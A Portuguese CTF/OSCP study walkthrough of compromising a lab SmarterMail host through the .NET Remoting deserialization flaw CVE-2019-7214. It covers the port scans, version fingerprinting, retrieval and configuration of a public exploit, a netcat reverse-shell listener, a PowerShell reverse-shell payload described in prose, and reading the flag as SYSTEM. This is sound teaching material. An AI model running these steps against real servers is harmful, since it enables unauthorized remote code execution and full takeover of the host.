---
tags: [ctf, walkthrough, didatico, smartermail, cve-2019-7214, oscp, dotnet-deserialization]
alvo: 192.168.193.65
servico: SmarterMail Build 6919/6985 (porta 9998 web / 17001 .NET Remoting)
cve: CVE-2019-7214
nivel: intermediario
status: comprometido (SYSTEM)
---

# Walkthrough Didático — SmarterMail RCE via .NET Deserialization (CVE-2019-7214)

> 🎯 **Objetivo deste documento:** explicar passo a passo, como se fosse a primeira vez, todo o raciocínio e os comandos usados para comprometer o host `192.168.193.65`. Não é um relatório para cliente — é material de estudo. Cada passo mostra o **comando executado** seguido da **saída real obtida**, com a **explicação parâmetro por parâmetro** e a **lógica de decisão** por trás de cada escolha — o que separa "copiar e colar exploit" de "entender o que está fazendo".

---

## Como usar este documento

Para cada etapa você vai encontrar:

- **O que fazer** — o comando em si
- **Como o comando foi montado** — quebra de cada flag/parâmetro usado
- **O que observar** — o que prestar atenção na saída
- **Por quê / decisão** — a lógica por trás do passo, para repetir o raciocínio em outro alvo

---

## Fase 0 — Preparação (VPN)

### O que fazer

```bash
ip addr show tun0 | grep "inet "
```

### Como o comando foi montado

| Parte | O que faz |
|---|---|
| `ip addr show tun0` | Lista as informações da interface de rede virtual `tun0`, criada pelo túnel OpenVPN/WireGuard do lab. |
| `grep "inet "` | Filtra só a linha com o IPv4 (o espaço depois de `inet` evita capturar `inet6` por engano). |

### Saída obtida

```
inet 192.168.45.205/24 brd 192.168.45.255 scope global tun0
```

### O que observar

Se essa interface não existir ou não tiver IP, **nada mais funciona** — nenhum pacote chega ao range `192.168.193.0/24` do lab. Esse é sempre o primeiro checkpoint antes de qualquer scan.

### Decisão

Guardamos o IP `192.168.45.205` porque ele será usado depois como `LHOST` no payload de reverse shell — é para onde o alvo vai se conectar de volta.

---

## Fase 1 — Reconhecimento em duas etapas (Nmap)

### Por que duas etapas e não uma só

Rodar `-p- -sC -sV` de uma vez em todas as 65535 portas demoraria muito, porque a detecção de versão/scripts é lenta. A estratégia é: primeiro descobrir **rapidamente** quais portas estão abertas (sem versão, sem scripts), e só depois rodar a varredura pesada apenas nessas portas.

### Etapa 1 — descobrir portas abertas

#### O que fazer

```bash
ports=$(nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.193.65 2>/dev/null | grep '^[0-9]' | cut -d'/' -f1 | tr '\n' ',' | sed 's/,$//')
echo "Portas: $ports"
```

#### Como o comando foi montado

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-p-` | Escaneia **todas** as 65535 portas TCP | Sem saber de antemão o que roda no host, não dá pra assumir só as portas "comuns" |
| `--open` | Mostra na saída apenas portas com estado `open`, omitindo `closed`/`filtered` | Reduz ruído — já filtra o que interessa |
| `-T5` | Define o *timing template* mais agressivo (0=paranoico, 5=insano) | Acelera bastante o scan em redes de lab controladas, onde não há risco de IDS reagir mal |
| `--min-rate=5000` | Força o nmap a manter, no mínimo, 5000 pacotes/segundo | Combinado com `-T5`, maximiza velocidade — essencial para varrer 65535 portas em segundos/minutos e não em horas |
| `-Pn` | Pula a etapa de *host discovery* (ping ICMP) e assume o host ativo | Muitos hosts de CTF bloqueiam ICMP no firewall mesmo estando "up" — sem essa flag o nmap poderia reportar erroneamente "host down" e nem escanear nada |
| `-n` | Desativa resolução de DNS reverso | Não precisamos de nome de host, e resolver DNS pra cada IP desperdiça tempo |
| `2>/dev/null` | Descarta mensagens de erro/aviso do stderr | Mantém a saída limpa para o `grep` seguinte funcionar sem ruído |
| `grep '^[0-9]'` | Filtra apenas linhas que começam com número (ex: `9998/tcp open...`) | É assim que a tabela de portas do nmap começa; ignora cabeçalhos e texto explicativo |
| `cut -d'/' -f1` | Corta a string pelo caractere `/` e pega o primeiro campo | A linha vem como `9998/tcp`, e só queremos o número da porta |
| `tr '\n' ','` | Troca quebras de linha por vírgulas | Precisamos transformar a lista vertical de portas numa string horizontal separada por vírgula, formato que o `-p` do nmap entende |
| `sed 's/,$//'` | Remove a vírgula sobrando no final da string | `tr` deixa uma vírgula extra no fim; sem removê-la o nmap pode interpretar errado |

#### Saída obtida

```
Portas: 21,80,135,139,445,5040,7680,9998,17001,49664,49665,49666,49667,49668,49669
```

#### O que observar

Duas portas chamam atenção imediata por **não serem padrão de um servidor Windows genérico**: `9998` (não é 80/443/8080 comum) e `17001` (bem incomum). Portas fora do padrão são sempre a primeira pista de "aqui tem uma aplicação customizada, vale a pena investigar".

---

### Etapa 2 — varredura detalhada só nas portas encontradas

#### O que fazer

```bash
nmap -p21,80,135,139,445,5040,7680,9998,17001,49664,49665,49666,49667,49668,49669 -sC -sV -oN /tmp/nmap_192.168.193.65.txt 192.168.193.65
```

#### Como o comando foi montado

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-p<lista>` | Restringe o scan só às portas já confirmadas como abertas | Evita repetir o trabalho de varrer as 65535 portas de novo — agora é só aprofundar |
| `-sC` | Roda os scripts padrão do NSE (*Nmap Scripting Engine*) | Traz informações extras como `ftp-anon`, `smb2-security-mode`, títulos de página HTTP, etc. |
| `-sV` | Ativa detecção de versão de serviço | É o que nos deu `Microsoft-IIS/10.0`, `Microsoft-HTTPAPI/2.0`, `MS .NET Remoting services` — pistas-chave |
| `-oN /tmp/nmap_...txt` | Salva a saída em formato texto legível no arquivo indicado | Serve de evidência/registro, permite reler sem re-escanear |

#### Saída obtida (resumida)

```
PORT      STATE SERVICE       VERSION
21/tcp    open  ftp           Microsoft ftpd
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
80/tcp    open  http          Microsoft IIS httpd 10.0
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds?
5040/tcp  open  unknown
7680/tcp  open  pando-pub?
9998/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_Requested resource was /interface/root
17001/tcp open  remoting      MS .NET Remoting services
49664-49669/tcp open msrpc    Microsoft Windows RPC
```

#### O que observar

1. **Porta 21 com FTP anônimo permitido** — sempre vale checar (`ftp` + login `anonymous`), mas nesse lab não trouxe credenciais úteis, então seguimos o caminho mais promissor.
2. **Porta 9998 redirecionando para `/interface/root`** — nome de rota bem específico, não genérico. Isso é praticamente uma assinatura de produto.
3. **Porta 17001 identificada como "MS .NET Remoting services"** — o nmap literalmente nomeou a tecnologia pra gente. `.NET Remoting` é uma tecnologia legada da Microsoft com **histórico conhecido de vulnerabilidades de deserialização insegura** — é um sinal de alerta para quem já viu esse tipo de CVE antes.

### Decisão

A combinação **"porta HTTP customizada" + ".NET Remoting exposto"** direciona a investigação: primeiro identificar o produto via a porta web (9998), depois validar se existe exploit público que abusa do .NET Remoting (17001).

---

## Fase 2 — Identificação do produto (fingerprint manual)

### O que fazer

```bash
curl -sI http://192.168.193.65:9998/
```

### Como o comando foi montado

| Parâmetro | O que faz |
|---|---|
| `-s` (*silent*) | Suprime a barra de progresso, deixa a saída limpa |
| `-I` (*head*) | Requisição `HEAD`: só os cabeçalhos de resposta, sem baixar o corpo — rápido para fingerprint inicial |

### Saída obtida

```
HTTP/1.1 302 Found
Server: Microsoft-IIS/10.0
X-AspNetMvc-Version: 5.2
Location: /interface/root
```

### O que observar

Um redirecionamento (`302`) para `/interface/root` — precisamos seguir esse link manualmente para ver o conteúdo real.

---

### O que fazer (aprofundando)

```bash
curl -s http://192.168.193.65:9998/interface/root | grep -iE "build|version"
```

### Como o comando foi montado

| Parâmetro | O que faz |
|---|---|
| `curl -s ... /interface/root` | Baixa o HTML completo da página de login |
| `grep -iE "build\|version"` | Filtra (case-insensitive, `-i`) linhas que contenham "build" OU "version" (`-E` habilita regex estendida para o `\|`) |

### Saída obtida

```html
var stProductVersion = "100.0.6919";
var stProductBuild = "6919 (Dec 11, 2018)";
```

### O que observar

Isso é ouro: o próprio HTML da tela de login **expõe a versão exata do produto em uma variável JavaScript** (`stProductBuild`). É um erro clássico de exposição de informação — muitas aplicações deixam esse tipo de metadado visível sem necessidade. Aqui identificamos: **SmarterMail, build 6919**.

### Decisão

Com produto e versão em mãos, o próximo passo natural é buscar exploits públicos conhecidos para essa versão específica.

---

## Fase 3 — Busca por exploit público

### O que fazer

```bash
searchsploit smartermail
```

### Como o comando foi montado

| Parte | O que faz |
|---|---|
| `searchsploit` | Ferramenta de busca offline no banco de dados local do Exploit-DB (instalado por padrão no Kali) |
| `smartermail` | Termo de busca — o nome do produto identificado na fase anterior |

### Saída obtida (relevante)

```
SmarterMail Build 6985 - Remote Code Execution | windows/remote/49216.py
```

### O que observar

Existe um exploit catalogado especificamente para o **build 6985**. Mesmo nosso alvo estando no build 6919 (uma versão anterior), isso não é motivo de descarte: CVEs de deserialização costumam afetar uma **faixa de versões** — o próprio título do exploit (lido na íntegra depois) confirma "SmarterMail **before** build 6985", ou seja, cobre exatamente a nossa versão 6919.

### Decisão

Não basta rodar o primeiro exploit encontrado — é preciso **ler o código-fonte** antes, para entender: (1) qual porta/protocolo ele ataca, (2) se bate com o que o nmap mostrou aberto, (3) quais variáveis precisam ser configuradas.

---

## Fase 4 — Análise do exploit antes de executar

### O que fazer

```bash
searchsploit -m windows/remote/49216.py
cat /tmp/49216.py | head -30
```

### Como o comando foi montado

| Parte | O que faz |
|---|---|
| `searchsploit -m <path>` | *Mirror*: copia o exploit do banco de dados local do Exploit-DB para o diretório atual, pronto para editar/executar |
| `head -30` | Mostra só as primeiras 30 linhas — o cabeçalho de comentários geralmente já explica o que o exploit faz |

### Saída obtida (cabeçalho do exploit)

```python
# Exploit Title: SmarterMail Build 6985 - Remote Code Execution
# CVE: CVE-2019-7214
#
# SmarterMail before build 6985 provides a .NET remoting endpoint
# which is vulnerable to a .NET deserialisation attack.

HOST='192.168.1.1'
PORT=17001
LHOST='192.168.1.2'
LPORT=4444
```

### O que observar — o raciocínio de validação

1. **`PORT=17001`** — bate exatamente com a porta que o nmap identificou como "MS .NET Remoting services". Essa é a confirmação de que estamos no caminho certo: **o exploit ataca a porta que já esperávamos**.
2. O comentário confirma "before build 6985" — nossa versão 6919 está dentro do range vulnerável.
3. O exploit tem 4 variáveis hardcoded no topo (`HOST`, `PORT`, `LHOST`, `LPORT`) que **precisam** ser ajustadas para o nosso cenário — esse é o erro mais comum de quem roda exploit sem ler: esquecer de trocar esses valores e o exploit falhar silenciosamente ou atacar o IP errado.

### Como o payload funciona (explicação técnica)

O exploit monta manualmente um pacote binário do protocolo `.NET Remoting` (cabeçalho `.NET`, versão, tipo de operação, URI do serviço `tcp://HOST:PORT/Servers`) e injeta como corpo um objeto serializado malicioso em Base64. Esse objeto usa uma técnica conhecida como **gadget chain** (`System.Diagnostics.Process.Start` disparado via `DelegateSerializationHolder`) — ou seja, ao desserializar o objeto, o .NET Remoting do SmarterMail acaba **instanciando e executando um processo do Windows** com os argumentos que quisermos, sem qualquer autenticação. É o mesmo princípio de outras vulnerabilidades famosas de deserialização .NET/Java (ex: ysoserial).

O comando que será executado no host remoto é:
```
cmd /c powershell.exe -encodedCommand <payload em base64>
```
E o `<payload>` é um script PowerShell que abre uma conexão TCP de volta para `LHOST:LPORT`, lê comandos da rede, executa via `iex` (*Invoke-Expression*) e devolve a saída — ou seja, uma **reverse shell manual em PowerShell**, sem depender de nenhum binário externo no alvo.

### Decisão

Antes de rodar, ajustamos as 4 variáveis para o nosso cenário real:

```python
HOST='192.168.193.65'    # IP do alvo
PORT=17001                # confirmado pelo nmap
LHOST='192.168.45.205'    # nosso IP na VPN (tun0)
LPORT=4455                # porta livre escolhida por nós para o listener
```

---

## Fase 5 — Subir o listener (receptor da reverse shell)

### O que fazer

```bash
nc -lnvp 4455
```

### Como o comando foi montado

| Parâmetro | O que faz |
|---|---|
| `-l` | Modo *listen* — o netcat fica esperando uma conexão de entrada, em vez de tentar se conectar a algo |
| `-n` | Não resolve DNS — evita travamentos desnecessários |
| `-v` | *Verbose* — mostra mensagens de status (quando alguém conectar, aparece aqui) |
| `-p 4455` | Porta local onde vamos escutar, precisa ser a mesma configurada como `LPORT` no exploit |

### O que observar / decisão importante

**O listener precisa estar de pé ANTES de disparar o exploit.** Se você rodar o exploit primeiro, o alvo tenta conectar, não encontra ninguém escutando, e a conexão simplesmente falha (sem erro visível do lado do exploit) — um dos erros mais comuns e frustrantes de quem está aprendendo, porque parece que "não deu nada" sem indicar o motivo.

> **Detalhe técnico desse payload específico:** diferente de uma reverse shell `bash -i` comum, essa é uma shell PowerShell "polling" — ela só executa e responde a comandos que **você envia ativamente** pela conexão. Isso significa que um `nc` comum em modo interativo funciona, mas se você quiser **automatizar o envio de múltiplos comandos com pausas** (como fizemos aqui via script Python), é preciso escrever um pequeno handler que manda o comando, espera alguns segundos, lê a resposta, e repete — porque não há prompt interativo tradicional esperando por você, é you quem precisa "empurrar" cada comando na conexão TCP.

---

## Fase 6 — Disparar o exploit

### O que fazer

```bash
python3 49216.py
```

### O que observar

O script não imprime nada na tela quando funciona (ele só monta o pacote binário e envia via socket TCP para a porta 17001, depois fecha a conexão). **Silêncio no exploit não é sinal de erro** — o resultado real aparece do lado do **listener**, não do exploit.

### Saída obtida no listener

```
listening on [any] 4455 ...
connect to [192.168.45.205] from (UNKNOWN) [192.168.193.65] 49913
```

### Decisão

A conexão chegou — a exploração funcionou. Agora é preciso confirmar o nível de acesso obtido.

---

## Fase 7 — Confirmar o nível de acesso

### O que fazer (dentro da shell recebida)

```powershell
whoami
hostname
whoami /priv
```

### Como o comando foi montado

| Comando | O que faz | Por que rodamos |
|---|---|---|
| `whoami` | Mostra o usuário sob o qual o processo atual está rodando | Primeira pergunta de qualquer pós-exploração: "quem eu sou agora?" |
| `hostname` | Mostra o nome do computador | Confirma em qual máquina estamos, útil em ambientes com múltiplos hosts |
| `whoami /priv` | Lista todos os privilégios Windows habilitados para o usuário atual | Mostra se há privilégios especiais (`SeDebugPrivilege`, `SeImpersonatePrivilege`, etc.) que poderiam ser usados para escalação, caso ainda não fôssemos admin |

### Saída obtida

```
nt authority\system
algernon
PRIVILEGES INFORMATION
----------------------
SeTcbPrivilege                Act as part of the operating system         Enabled
SeDebugPrivilege               Debug programs                              Enabled
SeImpersonatePrivilege         Impersonate a client after authentication   Enabled
... (lista completa de privilégios habilitados)
```

### O que observar

`nt authority\system` é o **usuário de sistema mais privilegiado possível no Windows** — equivalente a "root" no Linux, porém ainda mais poderoso (o SYSTEM tem acesso a recursos que nem o Administrador local acessa por padrão, como certas chaves de registro do kernel). Isso aconteceu porque o **serviço do SmarterMail (MailService.exe) roda como SYSTEM** no Windows por padrão — então qualquer RCE nesse serviço já entrega o nível máximo de acesso de uma vez, sem precisar de uma etapa separada de escalação de privilégios.

### Decisão

Como já estamos em SYSTEM, **não há necessidade de rodar Fase 5 (Escalação de Privilégios)** do fluxo padrão — pulamos direto para localizar a flag/prova de comprometimento.

---

## Fase 8 — Localizar a flag (proof.txt)

### O que fazer

```powershell
Get-ChildItem -Path C:\Users -Recurse -Include proof.txt,local.txt,flag.txt,*.txt -ErrorAction SilentlyContinue -Force | Select-Object -ExpandProperty FullName
```

### Como o comando foi montado

| Parâmetro | O que faz |
|---|---|
| `Get-ChildItem` | Equivalente PowerShell do `ls`/`find` — lista arquivos e pastas |
| `-Path C:\Users` | Ponto de partida da busca — pastas de usuários são o local mais provável para arquivos de "prova" em labs OffSec/HTB |
| `-Recurse` | Desce recursivamente em todas as subpastas |
| `-Include proof.txt,local.txt,flag.txt,*.txt` | Filtra só pelos nomes de arquivo mais prováveis de serem a flag, mais um curinga `*.txt` para não perder nada |
| `-ErrorAction SilentlyContinue` | Suprime erros de "acesso negado" em pastas protegidas, para a busca não interromper |
| `-Force` | Inclui arquivos ocultos/de sistema na busca |
| `Select-Object -ExpandProperty FullName` | Da saída completa do `Get-ChildItem` (que traz vários metadados), extrai só o campo do caminho completo — deixa a lista limpa e legível |

### Saída obtida (trecho relevante)

```
C:\Users\Administrator\Desktop\proof.txt
```

### O que observar

Em meio a dezenas de arquivos `.txt` irrelevantes (cache do Cortana, logs do Windows Defender, etc.), o padrão de nome **`proof.txt` dentro de `Desktop`** salta aos olhos — é a convenção clássica usada em laboratórios OffSec para marcar "prova de comprometimento total".

### Decisão

Ler o conteúdo desse arquivo específico.

---

## Fase 9 — Ler a flag

### O que fazer

```powershell
Get-Content C:\Users\Administrator\Desktop\proof.txt
```

### Como o comando foi montado

| Parte | O que faz |
|---|---|
| `Get-Content` | Equivalente PowerShell do `cat` — lê e imprime o conteúdo de um arquivo texto |
| `C:\Users\Administrator\Desktop\proof.txt` | Caminho completo encontrado na fase anterior |

### Saída obtida

```
ec3a463346b1931a0e560fafe6b64649
```

### O que observar

Esse valor é um hash MD32/UUID-like usado como identificador único de "prova" — é isso que se entrega como evidência de que o SYSTEM foi comprometido de ponta a ponta.

---

## Resumo do encadeamento (lição desse CTF)

```
nmap (2 fases) → porta 9998 (web) + porta 17001 (.NET Remoting)
→ fingerprint via código-fonte HTML (stProductBuild)
→ searchsploit → exploit CVE-2019-7214 (deserialização .NET)
→ validar porta do exploit == porta aberta no nmap
→ configurar HOST/LHOST/LPORT
→ subir listener ANTES do exploit
→ disparar exploit → conexão reversa como SYSTEM
→ Get-ChildItem recursivo em C:\Users → localizar proof.txt
→ Get-Content → flag
```

---

## Erros comuns que um iniciante cometeria aqui (e como evitar)

| Erro | Por que acontece | Como evitar |
|---|---|---|
| Rodar o exploit antes do listener | Não entender que a shell é *reversa* (o alvo conecta em você, não o contrário) | Sempre subir `nc -lnvp PORTA` primeiro, confirmar que está escutando, só depois disparar o exploit |
| Esquecer de trocar `HOST`/`LHOST`/`LPORT` no exploit | Copiar e colar sem ler o código | Sempre abrir o exploit num editor/`cat` antes de rodar, e localizar as variáveis de configuração no topo do arquivo |
| Achar que o exploit falhou porque não imprimiu nada | Muitos exploits de rede são "silenciosos" por design — o feedback real vem do listener | Verificar sempre o listener, não só a saída do exploit |
| Não confirmar a porta do exploit contra o nmap | Pular a etapa de leitura do código-fonte do exploit | Ler o cabeçalho de comentários do exploit e comparar a porta/protocolo citados com o que o nmap encontrou |
| Ficar preso tentando `whoami` numa shell "travada" sem entender que é uma shell "polling" | Não ler como o payload PowerShell foi construído (`while` lendo do socket) | Entender que alguns payloads exigem enviar comando e aguardar alguns segundos pela resposta, sem prompt interativo tradicional |
| Procurar a flag em lugares aleatórios | Não conhecer a convenção dos labs (`Desktop\proof.txt` / `local.txt`) | Buscar recursivamente por nomes-padrão (`proof.txt`, `local.txt`, `flag.txt`) em `C:\Users` logo após confirmar o nível de acesso |

---

## Referências

- CVE-2019-7214 — NCC Group Technical Advisory: Multiple Vulnerabilities in SmarterMail
- Exploit-DB #49216 — SmarterMail Build 6985 - Remote Code Execution
- Conceito de .NET Remoting Deserialization: mesma classe de falha explorada por ysoserial.net em outros contextos (BinaryFormatter inseguro)
